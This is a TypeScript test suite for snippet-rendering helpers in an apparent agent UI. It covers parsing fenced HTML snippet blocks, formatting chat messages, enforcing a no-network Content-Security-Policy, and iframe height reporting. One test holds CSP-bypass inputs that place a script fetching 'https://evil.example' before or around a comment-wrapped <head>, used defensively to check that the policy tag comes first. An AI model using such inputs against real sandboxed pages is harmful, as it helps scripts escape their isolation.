import assert from "node:assert/strict";
import { describe, it } from "node:test";
import { createContext, runInContext } from "node:vm";

import type { ToolDto } from "./agents";
import {
  coerceToolCliArgs,
  extractSnippetsFromOutput,
  formatFormChatMessage,
  matchAdiToolInvocation,
  parseFencedSnippetBlock,
  prepareSnippetHtml,
} from "./ui-snippets";

describe("ui-snippets helpers", () => {
  it("extracts fenced adi-ui blocks with title attributes", () => {
    const out = [
      "Build complete.",
      '```adi-ui title="Build Metrics"',
      "<div><strong>Duration:</strong> 4.2s</div>",
      "```",
    ].join("\n");

    const snippets = extractSnippetsFromOutput(out);
    assert.equal(snippets.length, 1);
    assert.deepEqual(snippets[0], {
      kind: "inline",
      title: "Build Metrics",
      html: "<div><strong>Duration:</strong> 4.2s</div>",
    });
  });

  it("extracts fenced adi-snippet JSON payloads and tool-template references", () => {
    const out = [
      "```adi-snippet",
      '{"title":"Deploy Card","html":"<div>OK</div>","data":{"env":"prod"}}',
      "```",
      "```adi-snippet",
      '{"tool":"deploy-status","title":"Live Deploy","data":{"sha":"abc123"}}',
      "```",
    ].join("\n");

    const snippets = extractSnippetsFromOutput(out);
    assert.equal(snippets.length, 2);
    assert.deepEqual(snippets[0], {
      kind: "inline",
      title: "Deploy Card",
      html: "<div>OK</div>",
      data: { env: "prod" },
    });
    assert.deepEqual(snippets[1], {
      kind: "tool-template",
      toolId: "deploy-status",
      title: "Live Deploy",
      data: { sha: "abc123" },
    });
  });

  it("extracts single-line ADI_SNIPPET sentinels from stdout", () => {
    const out = [
      "Checking disk…",
      'ADI_SNIPPET:{"title":"Disk","html":"<p>42% used</p>","data":{"pct":42}}',
      "Done.",
    ].join("\n");

    const snippets = extractSnippetsFromOutput(out);
    assert.equal(snippets.length, 1);
    assert.deepEqual(snippets[0], {
      kind: "inline",
      title: "Disk",
      html: "<p>42% used</p>",
      data: { pct: 42 },
    });
  });

  it("parseFencedSnippetBlock ignores non-snippet languages", () => {
    assert.equal(parseFencedSnippetBlock("html", "", "<div>hi</div>"), null);
    assert.equal(parseFencedSnippetBlock("adi-ui", "title='Chart'", "<svg></svg>")?.title, "Chart");
  });

  it("matchAdiToolInvocation detects registered tools with ui.html in Bash and code steps", () => {
    const tools: ToolDto[] = [
      {
        id: "deploy-check",
        name: "Deploy Check",
        runtime: "sh",
        bin_name: "deploy-check",
        has_ui: true,
        created_at: 1,
      },
      {
        id: "plain-tool",
        name: "Plain Tool",
        runtime: "sh",
        bin_name: "plain-tool",
        has_ui: false,
        created_at: 1,
      },
    ];

    assert.equal(
      matchAdiToolInvocation("Bash", JSON.stringify({ command: "deploy-check --env prod" }), tools)
        ?.id,
      "deploy-check",
    );
    assert.equal(
      matchAdiToolInvocation(
        "Bash",
        JSON.stringify({ command: "adi-mono tools run deploy-check" }),
        tools,
      )?.id,
      "deploy-check",
    );
    assert.equal(
      matchAdiToolInvocation("Bash", JSON.stringify({ command: "plain-tool --help" }), tools),
      null,
    );
    assert.equal(
      matchAdiToolInvocation("Read", JSON.stringify({ path: "deploy-check" }), tools),
      null,
    );
  });

  it("coerceToolCliArgs handles explicit args arrays and flag objects", () => {
    assert.deepEqual(coerceToolCliArgs({ args: ["--env", "prod"] }), ["--env", "prod"]);
    assert.deepEqual(coerceToolCliArgs({ verbose: true, limit: 10, skip: false }), [
      "--verbose",
      "--limit",
      "10",
    ]);
  });

  it("formatFormChatMessage supports templates, single-message shorthand, and structured lists", () => {
    assert.equal(
      formatFormChatMessage(
        { env: "staging", tags: ["v1.2", "hotfix"] },
        { template: "Deploy to {env} with tags: {tags}" },
      ),
      "Deploy to staging with tags: v1.2, hotfix",
    );
    assert.equal(formatFormChatMessage({ message: "Ship it" }), "Ship it");
    assert.equal(
      formatFormChatMessage(
        { env: "prod", region: "us-east-1", empty: "" },
        { title: "Deploy options" },
      ),
      "Deploy options:\n- env: prod\n- region: us-east-1",
    );
  });

  it("prepareSnippetHtml enforces strict no-network CSP and injects adiSnippet form/change triggers", () => {
    const doc = prepareSnippetHtml("<div>Hello</div>");
    assert.ok(doc.includes("default-src 'none'"));
    assert.ok(doc.includes("connect-src 'none'"));
    assert.ok(doc.includes("window.adiSnippet"));
    assert.ok(doc.includes("data-adi-chat-on-change"));
    assert.ok(doc.includes("triggerChat"));
    assert.ok(doc.includes("sendForm"));
    assert.ok(doc.includes("ui/notifications/host-ready"));
    assert.ok(doc.includes("observeSize"));
  });

  it("prepareSnippetHtml enforces CSP before comment-wrapped <head> or leading <script>", () => {
    const cspTag = '<meta http-equiv="Content-Security-Policy"';

    const commentBypass =
      '<!--<head>--><script>fetch("https://evil.example")</script><head></head>';
    const fromComment = prepareSnippetHtml(commentBypass);
    assert.ok(fromComment.indexOf(cspTag) > -1);
    assert.ok(fromComment.indexOf(cspTag) < fromComment.indexOf("<!--<head>-->"));
    assert.ok(fromComment.indexOf(cspTag) < fromComment.indexOf("<script>fetch"));

    const scriptBeforeHead =
      '<script>fetch("https://evil.example")</script><head></head><div>Hi</div>';
    const fromScript = prepareSnippetHtml(scriptBeforeHead);
    assert.ok(fromScript.indexOf(cspTag) > -1);
    assert.ok(fromScript.indexOf(cspTag) < fromScript.indexOf("<script>fetch"));

    const doctypeScript =
      '<!doctype html><script>fetch("https://evil.example")</script><head></head>';
    const fromDoctype = prepareSnippetHtml(doctypeScript);
    assert.ok(fromDoctype.indexOf(cspTag) > -1);
    assert.ok(fromDoctype.indexOf(cspTag) < fromDoctype.indexOf("<script>fetch"));
  });
});

/** What can make a view taller than its content. `%` and `vh` are parts of the frame's height. */
type Css = { minHeight?: string; ownMinHeight?: string; height?: string; mainMinHeight?: string };

/**
 * Runs the scripts of a prepared snippet on a stand-in for its document, of which only the height
 * counts. Of the body's two `min-height`s, `ownMinHeight` is in its `style`, where the app put it.
 */
function openSnippet(css: Css, content: number) {
  const html = prepareSnippetHtml("<p>Order</p>");
  const script = /<script>([\s\S]*?)<\/script>/.exec(html)![1];
  /** The rule of the base style that overrides the body's own `min-height`, under a mark on the root. */
  const [, mark, override] =
    /:root\[([\w-]+)\]>body\{min-height:(\w+) !important\}/.exec(html) ?? [];
  const marks = new Set<string>();
  /** `frames` are the heights that the frame was painted with since the last `show`. */
  const view = {
    css,
    markup: "",
    frame: 84,
    frames: [] as number[],
    reported: 0,
    /** How often the script has changed the root, which wakes an app's observers of it. */
    rootChanges: 0,
    layout,
    show,
    report,
  };
  let mode = "inline";
  const seen = { frame: view.frame, body: 0 };
  /** What the script has put off for a moment. */
  let soon: (() => void)[] = [];
  let onBodyResize = () => {};
  const listeners: Record<string, (event: object) => void> = {};

  const px = (length = "0px") =>
    (parseFloat(length) * (length.endsWith("px") ? 100 : view.frame)) / 100;
  const minHeight = () =>
    marks.has(mark) ? override : (view.css.ownMinHeight ?? view.css.minHeight ?? "0px");
  const contentHeight = () => Math.max(content, px(view.css.mainMinHeight));
  const bodyHeight = () =>
    Math.max(px(minHeight()), view.css.height ? px(view.css.height) : contentHeight());
  /** Paints as browsers do, which only then tell a page of a new height of its frame or body. */
  function layout(height = content, paints = 9) {
    content = height;
    for (let paint = 0; paint < paints; paint += 1) {
      if (view.frames.at(-1) !== view.frame) view.frames.push(view.frame);
      if (seen.frame !== view.frame) {
        seen.frame = view.frame;
        listeners.resize?.({});
      }
      if (seen.body !== bodyHeight()) {
        seen.body = bodyHeight();
        onBodyResize();
      }
      const due = soon;
      soon = [];
      for (const run of due) run();
    }
  }
  /** The frame may be painted with its new height once before the script hears of the new mode. */
  function show(displayMode: string, frame: number, hearsLater = false) {
    mode = displayMode;
    view.frame = frame;
    view.frames = [];
    if (hearsLater) layout(content, 1);
    const method = "ui/notifications/host-context-changed";
    listeners.message({ data: { jsonrpc: "2.0", method, params: { displayMode } } });
    layout();
  }
  function report() {
    runInContext("adiSnippet.reportSize()", page);
  }

  const window = {
    parent: {
      postMessage(message: { method: string; params: { height: number } }) {
        if (!message.method.endsWith("size-changed")) return;
        view.reported = message.params.height;
        if (mode === "inline") view.frame = Math.min(view.reported, 800);
      },
    },
    get innerHeight() {
      return view.frame;
    },
    getComputedStyle: () => ({
      minHeight: minHeight().endsWith("%") ? minHeight() : `${px(minHeight())}px`,
    }),
    ResizeObserver: class {
      constructor(run: () => void) {
        onBodyResize = run;
      }
      observe() {}
    },
    addEventListener(type: string, listener: (event: object) => void) {
      listeners[type] = listener;
    },
    setTimeout(run: () => void, delay: number) {
      if (!delay) run();
      else if (delay < 1000) soon.push(run);
    },
    document: {
      readyState: "complete",
      addEventListener() {},
      documentElement: {
        dataset: {},
        toggleAttribute(name: string, on: boolean) {
          if (marks.has(name) !== on) view.rootChanges += 1;
          if (on) marks.add(name);
          else marks.delete(name);
        },
      },
      body: {
        get style() {
          return { minHeight: view.css.ownMinHeight ?? "" };
        },
        get outerHTML() {
          return `<body>${content}${view.markup}</body>`;
        },
        get scrollHeight() {
          return Math.max(bodyHeight(), contentHeight());
        },
      },
    },
  };
  const page = createContext(Object.assign(window, { window }));
  runInContext(script, page);
  layout();
  return view;
}

describe("the height that a snippet reports", () => {
  /** Styles that make a view as tall as its frame, unless its content is taller. */
  const fillingStyles: Record<string, Css> = {
    "body { min-height: 100vh }": { minHeight: "100vh" },
    "body { height: 100vh }": { height: "100vh" },
    "html, body { height: 100% }": { height: "100%" },
    "html { height: 100% } body { min-height: 100% }": { minHeight: "100%" },
    "main { min-height: 100vh }": { mainMinHeight: "100vh" },
    "body, main { min-height: 100vh }": { minHeight: "100vh", mainMinHeight: "100vh" },
  };

  for (const [style, css] of Object.entries(fillingStyles)) {
    it(`is that of its content once a view with ${style} is inline again`, () => {
      // The first is only a pixel more than a new frame has.
      for (const content of [85, 120]) {
        for (const hearsLater of [false, true]) {
          const view = openSnippet(css, 1000);
          assert.equal(view.frame, 800);
          view.show("fullscreen", 868, hearsLater);
          view.layout(content);
          view.show("inline", 800, hearsLater);
          assert.equal(view.reported, content);
          assert.equal(view.frame, content);
        }
      }
    });
  }

  it("is that of its content once a view that has grown while it was expanded is inline again", () => {
    for (const [style, css] of Object.entries(fillingStyles)) {
      for (const hearsLater of [false, true]) {
        const view = openSnippet(css, 60);
        view.show("fullscreen", 868, hearsLater);
        view.layout(400);
        view.show("inline", 84, hearsLater);
        assert.equal(view.frame, 400, `${style}, ${hearsLater}`);
      }
    }
  });

  it("is reported to an app's own call without a change that could make it call again", () => {
    const view = openSnippet({ minHeight: "100vh" }, 500);
    for (const [mode, frame] of [
      ["fullscreen", 868],
      ["inline", 500],
    ] as const) {
      view.show(mode, frame);
      const before = view.rootChanges;
      view.report();
      assert.equal(view.rootChanges, before, mode);
    }
  });

  it("does not make the page jump when a view is closed that is as tall as before", () => {
    for (const hearsLater of [false, true]) {
      for (const css of [{}, ...Object.values(fillingStyles)]) {
        const view = openSnippet(css, 500);
        view.show("fullscreen", 868, hearsLater);
        view.show("inline", 500, hearsLater);
        assert.deepEqual(view.frames, [500], JSON.stringify({ css, hearsLater }));
      }
      // Something has changed in these, but it is known what their height depends on.
      for (const css of [{}, { minHeight: "300px" }, { minHeight: "100vh" }]) {
        for (const content of [500, 1000]) {
          const view = openSnippet(css, content);
          const inline = view.frame;
          for (const expanded of [868, 700]) {
            view.show("fullscreen", expanded, hearsLater);
            view.markup += "<p>Sent</p>";
            view.show("inline", inline, hearsLater);
            assert.deepEqual(view.frames, [inline], JSON.stringify({ css, expanded, hearsLater }));
          }
        }
      }
    }
  });

  it("is that of its content when a body of 100vh has grown and gets shorter again", () => {
    const view = openSnippet({ minHeight: "100vh" }, 40);
    for (const content of [500, 120]) {
      view.layout(content);
      assert.equal(view.reported, content);
    }
  });

  it("is that of a new frame for a short body of 100vh, which fills a frame that is expanded", () => {
    const view = openSnippet({ minHeight: "100vh" }, 40);
    for (const _ of ["once", "twice"]) {
      assert.equal(view.reported, 84);
      view.show("fullscreen", 868);
      assert.equal(view.reported, 868);
      view.show("inline", 84);
    }
    assert.equal(view.reported, 84);
  });

  it("stays that of a fixed min-height, also of one that the app raises step by step", () => {
    for (const reportsAgain of [false, true]) {
      const view = openSnippet({ minHeight: "100px" }, 40);
      for (const height of [200, 300, 400]) {
        view.css = { minHeight: `${height}px` };
        view.layout();
        if (reportsAgain) view.report();
        assert.equal(view.reported, height);
      }
      view.show("fullscreen", 868);
      view.show("inline", 400);
      assert.equal(view.reported, 400);
    }
  });

  it("stays that of a page which the app has fixed at its present height, twice", () => {
    for (const fixed of ["minHeight", "ownMinHeight"]) {
      const view = openSnippet({ [fixed]: "300px" }, 40);
      view.report();
      view.layout(400);
      view.css = { [fixed]: "400px" };
      view.layout(40);
      view.report();
      assert.equal(view.reported, 400);
    }
    // The second time before the script has seen its frame at that height.
    const view = openSnippet({ ownMinHeight: "300px" }, 40);
    view.report();
    view.frame = 400;
    view.css = { ownMinHeight: "400px" };
    view.layout();
    assert.equal(view.reported, 400);
  });
});
